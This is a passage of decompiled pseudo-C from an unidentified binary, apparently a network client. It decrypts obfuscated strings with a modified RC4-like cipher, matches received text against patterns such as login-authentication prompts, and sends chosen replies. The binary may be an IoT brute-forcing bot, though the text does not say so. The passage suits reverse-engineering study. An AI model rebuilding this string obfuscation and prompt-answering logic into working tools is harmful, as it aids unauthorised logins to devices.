                        sVar1 = (short)iVar32 + ((ushort)local_19bc & 0xff);
                        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        puVar28 = (uint *)(uint)*(byte *)((int)&local_278 + iVar33);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + ((uint)local_19bc & 0xff));
                        pcVar71 = (char *)((int)puVar28 + (int)pcVar71);
                        *(byte *)((int)&local_278 + ((uint)local_19bc & 0xff)) = bVar50;
                        if (-1 < (int)uVar97) {
                          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar75 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          ((uint)(pcVar71 + (int)local_19bc) & 0xff)
                                                          ) +
                                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                 uVar98;
                        uVar97 = uVar75 & 0xff;
                        puVar91 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4 ^
                                          (uVar75 << 3 | uVar97 >> 5));
                        *pbVar100 = (byte)puVar91;
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar98;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar94 + 0x166) = '\x01';
                  }
                  puVar46 = (uint *)*puVar90;
                  puVar94 = puVar46;
LAB_00050b78:
                  do {
                    puVar86 = puVar94;
                    if ((int)puVar86 < 2) {
                      if (piVar45 == (int *)0x0) goto LAB_00055804;
                      iVar32 = piVar45[1];
                      if (iVar32 < 1) {
                        local_19bc = (uint *)0x0;
                      }
                      else {
                        iVar33 = 0;
                        iVar34 = *piVar45;
                        do {
                          iVar35 = *(int *)(iVar34 + iVar33 * 4);
                          local_19bc = (uint *)FUN_0006a0a8(iVar35);
                          if (local_19bc <= puVar46) {
                            uVar102 = 0;
                            pcVar71 = pcVar70;
                            do {
                              puVar28 = (uint *)0x0;
                              if (local_19bc != (uint *)0x0) {
                                while( true ) {
                                  puVar94 = (uint *)(uint)*(byte *)(iVar35 + (int)puVar28);
                                  if (puVar94 != (uint *)0x3f) {
                                    puVar91 = (uint *)(uint)(byte)pcVar71[(int)puVar28];
                                  }
                                  if (puVar94 != (uint *)0x3f && puVar91 != puVar94) break;
                                  puVar28 = (uint *)((int)puVar28 + 1);
                                  if (local_19bc == puVar28) goto LAB_000534f8;
                                }
                              }
                              if (puVar28 == local_19bc) {
LAB_000534f8:
                                local_19bc = (uint *)(uVar102 + (int)local_19bc);
                                if (local_19bc != (uint *)0xffffffff) goto LAB_000541c8;
                                break;
                              }
                              uVar102 = uVar102 + 1;
                              pcVar71 = pcVar71 + 1;
                            } while (uVar102 <= (uint)((int)puVar46 - (int)local_19bc));
                          }
                          iVar33 = iVar33 + 1;
                        } while (iVar33 != iVar32);
                        local_19bc = (uint *)0x0;
LAB_000541c8:
                        if (0 < iVar32) {
                          iVar33 = 0;
                          do {
                            if (*(int *)(*piVar45 + iVar33 * 4) != 0) {
                              thunk_FUN_000623e0();
                              iVar32 = piVar45[1];
                              *(undefined4 *)(*piVar45 + iVar33 * 4) = 0;
                            }
                            iVar33 = iVar33 + 1;
                          } while (iVar33 < iVar32);
                        }
                      }
                      if (*piVar45 != 0) {
                        thunk_FUN_000623e0();
                      }
                      thunk_FUN_000623e0(piVar45);
                      puVar28 = local_19bc;
LAB_000543d8:
                      if (0 < (int)local_19bc) {
                        uVar102 = *puVar61;
                        if (uVar102 == 0) {
                          uVar102 = thunk_FUN_00062e90(0x19c);
                          *puVar61 = uVar102;
                          if (uVar102 != 0) {
                            iVar32 = 0;
                            FUN_00069918(uVar102,0,0x19c);
                            do {
                              if ((&DAT_00016c88)[iVar32 * 0x19c] == '\0') {
                                puVar88 = (&PTR_s_Login_authentication_00016c8c)[iVar32 * 0x67];
                                uVar102 = *puVar90;
                                uVar97 = FUN_0006a0a8(puVar88);
                                if (uVar97 <= uVar102) {
                                  uVar75 = uVar102 - uVar97;
                                  uVar98 = 0;
                                  pcVar71 = pcVar70;
                                  do {
                                    uVar78 = 0;
                                    if (uVar97 != 0) {
                                      while( true ) {
                                        uVar84 = (uint)(byte)puVar88[uVar78];
                                        if (uVar84 != 0x3f) {
                                          uVar102 = (uint)(byte)pcVar71[uVar78];
                                        }
                                        if (uVar84 != 0x3f && uVar102 != uVar84) break;
                                        uVar78 = uVar78 + 1;
                                        if (uVar97 == uVar78) goto LAB_0005442c;
                                      }
                                    }
                                    if (uVar78 == uVar97) {
LAB_0005442c:
                                      iVar33 = uVar98 + uVar97;
                                      goto joined_r0x00054980;
                                    }
                                    uVar98 = uVar98 + 1;
                                    pcVar71 = pcVar71 + 1;
                                  } while (uVar98 <= uVar75);
                                }
                              }
                              else {
                                pcVar71 = (&PTR_s_Login_authentication_00016c8c)[iVar32 * 0x67];
                                cVar74 = *pcVar71;
                                if (cVar74 == '\0') {
                                  uVar102 = 0;
                                }
                                else {
                                  iVar33 = 0;
                                  iVar34 = 1;
                                  pcVar80 = pcVar71;
                                  uVar97 = 1;
                                  uVar98 = 0;
                                  do {
                                    uVar102 = uVar97;
                                    switch(cVar74) {
                                    case '$':
                                      uVar21 = 3;
                                      goto LAB_0005471c;
                                    default:
                                      (&DAT_00091e54)[uVar98 * 8] = 7;
                                      *(char *)(uVar98 * 8 + 0x91e58) = cVar74;
                                      break;
                                    case '*':
                                      (&DAT_00091e54)[uVar98 * 8] = 5;
                                      break;
                                    case '+':
                                      (&DAT_00091e54)[uVar98 * 8] = 6;
                                      break;
                                    case '.':
                                      uVar21 = 1;
                                      goto LAB_0005471c;
                                    case '?':
                                      uVar21 = 4;
                                      goto LAB_0005471c;
                                    case '[':
                                      if (pcVar71[iVar33 + 1] == '^') {
                                        (&DAT_00091e54)[uVar98 * 8] = 9;
                                        iVar33 = iVar33 + 1;
                                        if (pcVar80[2] == '\0') goto LAB_00054438;
                                      }
                                      else {
                                        (&DAT_00091e54)[uVar98 * 8] = 8;
                                      }
                                      cVar74 = pcVar71[iVar33 + 1];
                                      iVar35 = iVar34;
                                      iVar36 = iVar34;
                                      iVar37 = iVar33 + 1;
                                      if (cVar74 == '\\') goto LAB_000547a0;
                                      while (iVar33 = iVar37, cVar74 != '\0' && cVar74 != ']') {
                                        if (0x27 < iVar35) goto LAB_00054438;
                                        while( true ) {
                                          iVar36 = iVar35 + 1;
                                          *(char *)(iVar35 + 0x92380) = cVar74;
                                          cVar74 = pcVar71[iVar33 + 1];
                                          iVar35 = iVar36;
                                          iVar37 = iVar33 + 1;
                                          if (cVar74 != '\\') break;
LAB_000547a0:
                                          if ((0x26 < iVar36) ||
                                             (iVar33 = iVar33 + 2, pcVar71[iVar33] == '\0'))
                                          goto LAB_00054438;
                                          iVar35 = iVar36 + 1;
                                          *(undefined1 *)(iVar36 + 0x92380) = 0x5c;
                                          cVar74 = pcVar71[iVar33];
                                        }
                                      }
                                      if (0x27 < iVar35) goto LAB_00054438;
                                      *(undefined1 *)(iVar35 + 0x92380) = 0;
                                      iVar36 = iVar34 + 0x92380;
                                      iVar34 = iVar35 + 1;
                                      *(int *)(uVar98 * 8 + 0x91e58) = iVar36;
                                      break;
                                    case '\\':
                                      iVar35 = iVar33 + 1;
                                      switch(pcVar71[iVar35]) {
                                      case 'D':
                                        (&DAT_00091e54)[uVar98 * 8] = 0xb;
                                        iVar33 = iVar35;
                                        break;
                                      case 'E':
                                      case 'F':
                                      case 'G':
                                      case 'H':
                                      case 'I':
                                      case 'J':
                                      case 'K':
                                      case 'L':
                                      case 'M':
                                      case 'N':
                                      case 'O':
                                      case 'P':
                                      case 'Q':
                                      case 'R':
                                      case 'T':
                                      case 'U':
                                      case 'V':
                                      case 'X':
                                      case 'Y':
                                      case 'Z':
                                      case '[':
                                      case '\\':
                                      case ']':
                                      case '^':
                                      case '_':
                                      case '`':
                                      case 'a':
                                      case 'b':
                                      case 'c':
                                      case 'e':
                                      case 'f':
                                      case 'g':
                                      case 'h':
                                      case 'i':
                                      case 'j':
                                      case 'k':
                                      case 'l':
                                      case 'm':
                                      case 'n':
                                      case 'o':
                                      case 'p':
                                      case 'q':
                                      case 'r':
                                      case 't':
                                      case 'u':
                                      case 'v':
switchD_00054614_caseD_45:
                                        (&DAT_00091e54)[uVar98 * 8] = 7;
                                        *(char *)(uVar98 * 8 + 0x91e58) = pcVar71[iVar35];
                                        iVar33 = iVar35;
                                        break;
                                      case 'S':
                                        (&DAT_00091e54)[uVar98 * 8] = 0xf;
                                        iVar33 = iVar35;
                                        break;
                                      case 'W':
                                        (&DAT_00091e54)[uVar98 * 8] = 0xd;
                                        iVar33 = iVar35;
                                        break;
                                      case 'd':
                                        (&DAT_00091e54)[uVar98 * 8] = 10;
                                        iVar33 = iVar35;
                                        break;
                                      case 's':
                                        (&DAT_00091e54)[uVar98 * 8] = 0xe;
                                        iVar33 = iVar35;
                                        break;
                                      case 'w':
                                        (&DAT_00091e54)[uVar98 * 8] = 0xc;
                                        iVar33 = iVar35;
                                        break;
                                      default:
                                        if (pcVar71[iVar35] != '\0') goto switchD_00054614_caseD_45;
                                      }
                                      break;
                                    case '^':
                                      uVar21 = 2;
LAB_0005471c:
                                      (&DAT_00091e54)[uVar98 * 8] = uVar21;
                                    }
                                    if (pcVar71[iVar33] == '\0') goto LAB_00054438;
                                    iVar33 = iVar33 + 1;
                                    pcVar80 = pcVar71 + iVar33;
                                    cVar74 = *pcVar80;
                                  } while ((cVar74 != '\0') &&
                                          (uVar97 = uVar102 + 1, uVar98 = uVar102, uVar102 < 0x1d));
                                }
                                local_1278 = local_1278 & 0xffffffff00000000;
                                (&DAT_00091e54)[uVar102 * 8] = 0;
                                if (DAT_00091e54 == '\x02') {
                                  iVar33 = FUN_00060f88(&DAT_00091e5c,puVar68,&local_1278);
                                  iVar33 = iVar33 + -1;
joined_r0x00054980:
                                  if (iVar33 != -1) {
                                    FUN_00037950(*puVar61,&DAT_00016c88 + iVar32 * 0x19c,0x19c);
                                    local_278 = CONCAT44(local_278._4_4_,*puVar62);
                                    FUN_00064880(&local_278,&local_1278);
                                    uVar102 = *puVar61;
                                    uVar98 = (uint)*(byte *)(uVar102 + 0x198);
                                    uVar97 = 0x28;
                                    if (uVar98 < 0x28) {
                                      uVar97 = uVar98;
                                    }
                                    puVar28 = puVar61;
                                    if (uVar98 < uVar97 + 10) {
                                      local_19ac = DAT_000922d8;
                                      uVar75 = DAT_000922d4;
                                      puVar28 = DAT_000922c8;
                                      uVar78 = DAT_000922e0;
                                      uVar84 = DAT_000922d0;
                                      uVar101 = DAT_000922cc;
                                      uVar99 = DAT_000922e4;
                                      uVar103 = DAT_000922dc;
                                      do {
                                        uVar73 = uVar84 ^ uVar78;
                                        uVar48 = uVar75 ^ uVar99;
                                        uVar77 = uVar48 ^ uVar101;
                                        uVar81 = uVar73 << 0xd | uVar48 >> 0x13;
                                        uVar48 = uVar48 << 0xd | uVar73 >> 0x13;
                                        uVar73 = uVar73 ^ (uint)puVar28;
                                        iVar32 = uVar81 + uVar77 + (uint)CARRY4(uVar48,uVar73);
                                        lVar7 = ZEXT48((char *)(uVar78 + (int)puVar28)) * 0xaaaaaaab
                                        ;
                                        uVar78 = (uVar99 + uVar101 +
                                                 (uint)CARRY4(uVar78,(uint)puVar28)) * -0x55555555 +
                                                 (int)(uVar78 + (int)puVar28) * -0x55555556 +
                                                 (int)((ulonglong)lVar7 >> 0x20);
                                        if (uVar78 < 0x55555556 &&
                                            (uint)(0x55555555 < (uint)lVar7) <= uVar78 + 0xaaaaaaab)
                                        {
                                          FUN_00038088(uVar48 + uVar73,iVar32,0x2cf0,0);
                                          uVar49 = extraout_r2_01 & 0x3ff8;
                                          puVar83 = (undefined4 *)&DAT_00023c24;
                                        }
                                        else {
                                          FUN_00038088(uVar48 + uVar73,iVar32,0x4e0,0);
                                          uVar49 = extraout_r2_00 & 0x7f8;
                                          puVar83 = &DAT_000167a8;
                                        }
                                        uVar95 = uVar103 ^ uVar101 ^ uVar75;
                                        uVar47 = local_19ac ^ (uint)puVar28 ^ uVar84;
                                        uVar75 = uVar103 ^ uVar101 ^
                                                 (uVar75 << 0x11 | uVar84 >> 0xf) ^ uVar77;
                                        uVar103 = uVar75 ^ (uVar95 << 0x11 | uVar47 >> 0xf);
                                        uVar81 = uVar95 ^ uVar81;
                                        uVar101 = uVar81 ^ uVar77;
                                        uVar48 = uVar47 ^ uVar48;
                                        uVar78 = uVar81 << 0xd | uVar48 >> 0x13;
                                        uVar99 = uVar48 << 0xd | uVar81 >> 0x13;
                                        uVar84 = local_19ac ^ (uint)puVar28 ^ uVar84 << 0x11 ^
                                                 uVar73;
                                        puVar28 = (uint *)(uVar48 ^ uVar73);
                                        local_19ac = uVar84 ^ uVar47 << 0x11;
                                        uVar84 = uVar84 ^ uVar47;
                                        uVar75 = uVar75 ^ uVar95;
                                        iVar32 = uVar102 + uVar98 * 8;
                                        uVar72 = ((undefined4 *)((int)puVar83 + uVar49))[1];
                                        uVar98 = uVar98 + 1;
                                        *(undefined4 *)(iVar32 + 8) =
                                             *(undefined4 *)((int)puVar83 + uVar49);
                                        *(undefined4 *)(iVar32 + 0xc) = uVar72;
                                      } while ((uVar97 + 10 & 0xff) != uVar98);
                                      *(char *)(uVar102 + 0x198) = (char)uVar98;
                                      DAT_000922c8 = puVar28;
                                      DAT_000922cc = uVar101;
                                      DAT_000922d0 = uVar84;
                                      DAT_000922d4 = uVar75;
                                      DAT_000922d8 = local_19ac;
                                      DAT_000922dc = uVar103;
                                      DAT_000922e0 = uVar78;
                                      DAT_000922e4 = uVar99;
                                    }
                                    if (100 < (uVar98 & 0xff)) {
                                      *(undefined1 *)(uVar102 + 0x198) = 100;
                                    }
                                    goto LAB_00054eb8;
                                  }
                                }
                                else {
                                  iVar33 = 0;
                                  do {
                                    pcVar71 = pcVar70 + iVar33;
                                    iVar34 = FUN_00060f88(&DAT_00091e54,pcVar71,&local_1278);
                                    if (iVar34 != 0) {
                                      if (*pcVar71 != '\0') goto joined_r0x00054980;
                                      break;
                                    }
                                    iVar33 = iVar33 + 1;
                                  } while (*pcVar71 != '\0');
                                }
                              }
LAB_00054438:
                              iVar32 = iVar32 + 1;
                            } while (iVar32 != 0x81);
                            iVar32 = 0;
                            FUN_00069918(*puVar61,0,0x19c);
                            uVar102 = *puVar61;
                            *(undefined4 *)(uVar102 + 8) = uVar15;
                            *(undefined4 *)(uVar102 + 0xc) = uVar16;
                            *(undefined1 *)(uVar102 + 0x198) = 0;
                            *(undefined4 *)(uVar102 + 4) = 0;
                            puVar28 = DAT_000922c8;
                            uVar102 = *puVar61;
                            *(undefined4 *)(uVar102 + 0x10) = uVar17;
                            *(undefined **)(uVar102 + 0x14) = puVar18;
                            local_19b0 = (uint *)DAT_000922d8;
                            uVar102 = *puVar61;
                            local_19ac = DAT_000922dc;
                            uVar97 = DAT_000922e0;
                            uVar98 = DAT_000922d0;
                            uVar75 = DAT_000922d4;
                            uVar78 = DAT_000922cc;
                            uVar84 = DAT_000922e4;
                            do {
                              uVar101 = uVar75 ^ uVar84;
                              uVar99 = uVar98 ^ uVar97;
                              uVar103 = uVar101 ^ uVar78;
                              uVar48 = uVar99 << 0xd | uVar101 >> 0x13;
                              uVar101 = uVar101 << 0xd | uVar99 >> 0x13;
                              uVar99 = uVar99 ^ (uint)puVar28;
                              iVar33 = uVar48 + uVar103 + (uint)CARRY4(uVar101,uVar99);
                              lVar7 = ZEXT48((char *)(uVar97 + (int)puVar28)) * 0xaaaaaaab;
                              uVar97 = (uVar84 + uVar78 + (uint)CARRY4(uVar97,(uint)puVar28)) *
                                       -0x55555555 +
                                       (int)(uVar97 + (int)puVar28) * -0x55555556 +
                                       (int)((ulonglong)lVar7 >> 0x20);
                              if (uVar97 < 0x55555556 &&
                                  (uint)(0x55555555 < (uint)lVar7) <= uVar97 + 0xaaaaaaab) {
                                FUN_00038088(uVar101 + uVar99,iVar33,0x2cf0,0);
                                uVar73 = extraout_r2_03 & 0x3ff8;
                                puVar83 = (undefined4 *)&DAT_00023c24;
                              }
                              else {
                                FUN_00038088(uVar101 + uVar99,iVar33,0x4e0,0);
                                uVar73 = extraout_r2_02 & 0x7f8;
                                puVar83 = &DAT_000167a8;
                              }
                              uVar97 = local_19ac ^ uVar78 ^ uVar75;
                              uVar77 = (uint)local_19b0 ^ (uint)puVar28 ^ uVar98;
                              uVar75 = local_19ac ^ uVar78 ^ (uVar75 << 0x11 | uVar98 >> 0xf) ^
                                       uVar103;
                              local_19ac = uVar75 ^ (uVar97 << 0x11 | uVar77 >> 0xf);
                              uVar98 = (uint)local_19b0 ^ (uint)puVar28 ^ uVar98 << 0x11 ^ uVar99;
                              uVar75 = uVar75 ^ uVar97;
                              uVar97 = uVar97 ^ uVar48;
                              local_19b0 = (uint *)(uVar98 ^ uVar77 << 0x11);
                              uVar98 = uVar98 ^ uVar77;
                              uVar77 = uVar77 ^ uVar101;
                              uVar78 = uVar97 ^ uVar103;
                              uVar84 = uVar77 << 0xd | uVar97 >> 0x13;
                              uVar97 = uVar97 << 0xd | uVar77 >> 0x13;
                              puVar28 = (uint *)(uVar77 ^ uVar99);
                              iVar33 = uVar102 + iVar32 * 8;
                              iVar32 = iVar32 + 1;
                              uVar72 = ((undefined4 *)((int)puVar83 + uVar73))[1];
                              *(undefined4 *)(iVar33 + 0x18) =
                                   *(undefined4 *)((int)puVar83 + uVar73);
                              *(undefined4 *)(iVar33 + 0x1c) = uVar72;
                            } while (iVar32 != 0x12);
                            *(undefined1 *)(uVar102 + 0x198) = 0x14;
                            DAT_000922c8 = puVar28;
                            DAT_000922cc = uVar78;
                            DAT_000922d0 = uVar98;
                            DAT_000922d4 = uVar75;
                            DAT_000922d8 = (uint)local_19b0;
                            DAT_000922dc = local_19ac;
                            DAT_000922e0 = uVar97;
                            DAT_000922e4 = uVar84;
                            goto LAB_00054eb8;
                          }
                          if (-1 < (int)*puVar52) {
                            FUN_0006b6d4();
                          }
                          if (*puVar65 < 3) {
                            iVar32 = (&DAT_00091e08)[*puVar65 * 9];
                            if (0 < iVar32) {
                              (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
                            }
                          }
                          *puVar59 = 0;
                          *puVar65 = 0xffffffff;
                          *puVar58 = 0;
                          if (*puVar57 != 0) {
                            thunk_FUN_000623e0();
                            *puVar57 = 0;
                            *puVar56 = 0;
                            *puVar79 = 0;
                          }
                          uVar102 = *puVar61;
                          goto joined_r0x000550d4;
                        }
LAB_00054eb8:
                        uVar97 = *puVar52;
                        puVar83 = (undefined4 *)(uVar102 + (uint)*pbVar55 * 8 + 8);
                        uVar92 = *puVar83;
                        puVar96[0x113] = (uint)puVar83;
                        uVar72 = FUN_0006a0a8(uVar92);
                        FUN_00064a14(uVar97,uVar92,uVar72);
                        FUN_00064a14(*puVar52,"\r\n",2);
                        *puVar76 = 4;
                        goto joined_r0x00051bd4;
                      }
                      goto LAB_00055804;
                    }
                    uVar102 = (byte)pcVar69[(int)puVar86] - 0x23;
                    if (0x1b < uVar102) {
                      puVar94 = (uint *)((int)puVar86 + -1);
                      if (uVar102 < 0x1c) goto LAB_00050bb8;
                      goto LAB_00050b78;
                    }
                    puVar94 = puVar86;
                    if ((1 << (uVar102 & 0xff) & 0x8800007U) == 0) {
                      puVar94 = local_19bc;
                    }
                    local_19bc = puVar94;
                    puVar94 = (uint *)((int)puVar86 + -1);
                    if (0x1b < uVar102) goto LAB_00050b78;
LAB_00050bb8:
                    puVar94 = (uint *)((int)puVar86 + -1);
                    if ((1 << (uVar102 & 0xff) & 0x8800007U) != 0) goto LAB_000543d8;
                  } while( true );
                case 4:
                  if (*(char *)((int)DAT_0009224c + 0x16e) != '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar94[0x5a];
                    uVar102 = (uint)(ushort)puVar94[0x5b];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      bVar50 = 0;
                      cVar74 = '\0';
                      uVar97 = 1;
                      do {
                        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        cVar3 = *(char *)((int)&local_278 + iVar32);
                        bVar50 = cVar3 + bVar50;
                        sVar1 = (short)iVar32 + (ushort)bVar50;
                        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        cVar4 = *(char *)((int)&local_278 + iVar33);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uint)bVar50);
                        cVar74 = cVar4 + cVar74;
                        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                        if (-1 < (int)uVar97) {
                          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar75 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (uint)(byte)(cVar74 + bVar50)) +
                                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                 uVar98;
                        uVar97 = uVar75 & 0xff;
                        *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                    ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar98;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar94 + 0x16e) = '\0';
                  }
                  uVar107 = FUN_00058624(puVar94[0x5a],&DAT_0001527e);
                  puVar28 = DAT_0009224c;
                  local_19bc = (uint *)((ulonglong)uVar107 >> 0x20);
                  piVar45 = (int *)uVar107;
                  if (*(char *)((int)DAT_0009224c + 0x16e) == '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar28[0x5a];
                    uVar102 = (uint)(ushort)puVar28[0x5b];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    local_19bc = extraout_r1_01;
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      local_19bc = (uint *)0x0;
                      iVar33 = 0;
                      uVar97 = 1;
                      do {
                        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        bVar50 = *(byte *)((int)&local_278 + iVar32);
                        local_19bc = (uint *)((uint)bVar50 + (int)local_19bc);
                        sVar1 = (short)iVar32 + ((ushort)local_19bc & 0xff);
                        iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        bVar2 = *(byte *)((int)&local_278 + iVar34);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + ((uint)local_19bc & 0xff));
                        iVar33 = (uint)bVar2 + iVar33;
                        *(byte *)((int)&local_278 + ((uint)local_19bc & 0xff)) = bVar50;
                        if (-1 < (int)uVar97) {
                          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar75 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          ((uint)(iVar33 + (int)local_19bc) & 0xff))
                                           + (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^
                                 uVar98;
                        uVar97 = uVar75 & 0xff;
                        *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                    ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar98;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar28 + 0x16e) = '\x01';
                  }
                  puVar94 = (uint *)0x1;
                  puVar46 = (uint *)*puVar90;
                  puVar91 = puVar46;
LAB_000505e0:
                  puVar86 = puVar91;
                  if (1 < (int)puVar86) {
                    uVar102 = (byte)pcVar69[(int)puVar86] - 0x23;
                    if (0x1b < uVar102) {
                      puVar91 = (uint *)((int)puVar86 + -1);
                      if (uVar102 < 0x1c) goto LAB_00050620;
                      goto LAB_000505e0;
                    }
                    puVar91 = puVar86;
                    if ((1 << (uVar102 & 0xff) & 0x8800007U) == 0) {
                      puVar91 = local_19bc;
                    }
                    local_19bc = puVar91;
                    puVar91 = (uint *)((int)puVar86 + -1);
                    if (0x1b < uVar102) goto LAB_000505e0;
LAB_00050620:
                    puVar91 = (uint *)((int)puVar86 + -1);
                    if ((1 << (uVar102 & 0xff) & 0x8800007U) != 0) goto joined_r0x000543a4;
                    goto LAB_000505e0;
                  }
                  if (piVar45 == (int *)0x0) goto LAB_0005513c;
                  iVar32 = piVar45[1];
                  if (iVar32 < 1) {
                    local_19bc = (uint *)0x0;
                  }
                  else {
                    iVar34 = *piVar45;
                    iVar33 = 0;
                    do {
                      iVar35 = *(int *)(iVar34 + iVar33 * 4);
                      local_19bc = (uint *)FUN_0006a0a8(iVar35);
                      if (local_19bc <= puVar46) {
                        uVar102 = 0;
                        pcVar71 = pcVar70;
                        do {
                          puVar28 = (uint *)0x0;
                          if (local_19bc != (uint *)0x0) {
                            while( true ) {
                              puVar91 = (uint *)(uint)*(byte *)(iVar35 + (int)puVar28);
                              if (puVar91 != (uint *)0x3f) {
                                puVar94 = (uint *)(uint)(byte)pcVar71[(int)puVar28];
                              }
                              if (puVar91 != (uint *)0x3f && puVar94 != puVar91) break;
                              puVar28 = (uint *)((int)puVar28 + 1);
                              if (local_19bc == puVar28) goto LAB_0005344c;
                            }
                          }
                          if (puVar28 == local_19bc) {
LAB_0005344c:
                            local_19bc = (uint *)(uVar102 + (int)local_19bc);
                            if (local_19bc != (uint *)0xffffffff) goto LAB_0005416c;
                            break;
                          }
                          uVar102 = uVar102 + 1;
                          pcVar71 = pcVar71 + 1;
                        } while (uVar102 <= (uint)((int)puVar46 - (int)local_19bc));
                      }
                      iVar33 = iVar33 + 1;
                    } while (iVar33 != iVar32);
                    local_19bc = (uint *)0x0;
LAB_0005416c:
                    if (0 < iVar32) {
                      iVar33 = 0;
                      do {
                        if (*(int *)(*piVar45 + iVar33 * 4) != 0) {
                          thunk_FUN_000623e0();
                          iVar32 = piVar45[1];
                          *(undefined4 *)(*piVar45 + iVar33 * 4) = 0;
                        }
                        iVar33 = iVar33 + 1;
                      } while (iVar33 < iVar32);
                    }
                  }
                  if (*piVar45 != 0) {
                    thunk_FUN_000623e0();
                  }
                  thunk_FUN_000623e0(piVar45);
joined_r0x000543a4:
                  puVar28 = DAT_0009224c;
                  puVar94 = puVar52;
                  DAT_0009224c = puVar28;
                  if (0 < (int)local_19bc) {
                    uVar102 = *puVar52;
                    uVar92 = *(undefined4 *)(puVar96[0x113] + 4);
                    uVar72 = FUN_0006a0a8(uVar92);
                    FUN_00064a14(uVar102,uVar92,uVar72);
                    FUN_00064a14(*puVar52,"\r\n",2);
                    uVar102 = 5;
                    goto LAB_0005151c;
                  }
LAB_0005513c:
                  if (*(char *)((int)puVar28 + 0x176) != '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar28[0x5c];
                    uVar102 = (uint)(ushort)puVar28[0x5d];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      bVar50 = 0;
                      cVar74 = '\0';
                      uVar97 = 1;
                      do {
                        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        cVar3 = *(char *)((int)&local_278 + iVar32);
                        bVar50 = cVar3 + bVar50;
                        sVar1 = (short)iVar32 + (ushort)bVar50;
                        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        cVar4 = *(char *)((int)&local_278 + iVar33);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uint)bVar50);
                        cVar74 = cVar4 + cVar74;
                        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                        if (-1 < (int)uVar97) {
                          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar75 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (uint)(byte)(cVar74 + bVar50)) +
                                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                 uVar98;
                        uVar97 = uVar75 & 0xff;
                        puVar94 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4 ^
                                          (uVar75 << 3 | uVar97 >> 5));
                        *pbVar100 = (byte)puVar94;
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar98;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar28 + 0x176) = '\0';
                  }
                  piVar45 = (int *)FUN_00058624(puVar28[0x5c],&DAT_0001527e);
                  puVar91 = DAT_0009224c;
                  if (*(char *)((int)DAT_0009224c + 0x176) == '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar91[0x5c];
                    uVar102 = (uint)(ushort)puVar91[0x5d];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    puVar28 = (uint *)&local_1278;
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      bVar50 = 0;
                      cVar74 = '\0';
                      uVar97 = 1;
                      do {
                        iVar32 = (iVar32 + 1) % 0x100;
                        cVar3 = *(char *)((int)&local_278 + iVar32);
                        bVar50 = cVar3 + bVar50;
                        sVar1 = (short)iVar32 + (ushort)bVar50;
                        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
